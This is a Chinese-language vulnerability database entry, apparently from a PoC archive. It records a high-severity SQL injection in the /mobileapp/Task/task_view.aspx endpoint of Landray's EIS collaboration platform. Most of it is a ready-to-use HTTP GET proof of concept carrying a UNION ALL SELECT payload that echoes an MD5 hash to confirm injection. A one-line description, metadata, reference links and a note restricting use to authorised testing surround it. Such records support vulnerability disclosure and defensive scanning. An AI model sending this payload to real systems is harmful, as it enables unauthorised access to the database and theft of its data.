---
title: 蓝凌EIS智慧协助平台 /mobileapp/Task/task_view.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2024-04-29'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/6b8a8e44-9e7c-4f81-9d23-303891f1900e
biupoc_url: https://poc.biu.life/ti/EDb7gIxR1Q8JBnLi2rBGN6XtqpfzLux2N-rW6xoUOfznJGw83Wq9N-IMFN1DbQYaNFa0um1KW1sEZfSD_W6fqWicWC7QcIfLqGrMXLk4iT7Jn1xOfCnNBgWsMlgKeaQ4aRDBuV8
references:
- https://stack.chaitin.com/vuldb/detail/6b8a8e44-9e7c-4f81-9d23-303891f1900e
---

# 蓝凌EIS智慧协助平台 /mobileapp/Task/task_view.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EDb7gIxR1Q8JBnLi2rBGN6XtqpfzLux2N-rW6xoUOfznJGw83Wq9N-IMFN1DbQYaNFa0um1KW1sEZfSD_W6fqWicWC7QcIfLqGrMXLk4iT7Jn1xOfCnNBgWsMlgKeaQ4aRDBuV8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2024-04-29
- **PoC 状态**：Public

## 描述

蓝凌EIS智慧协助平台 /mobileapp/Task/task_view.aspx SQL注入漏洞。

## PoC

```http
GET /mobileapp/Task/task_view.aspx?id=1+UNION+ALL+SELECT+NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,sys.fn_sqlvarbasetostr(HashBytes('MD5','5345')),NULL,NULL--+muVwfDUP HTTP/1.1
```

独立文件：[`pocs/2024/2024_蓝凌eis智慧协助平台-mobileapp-task-task-view-aspx-sql注入漏洞.http`](../../pocs/2024/2024_蓝凌eis智慧协助平台-mobileapp-task-task-view-aspx-sql注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/6b8a8e44-9e7c-4f81-9d23-303891f1900e
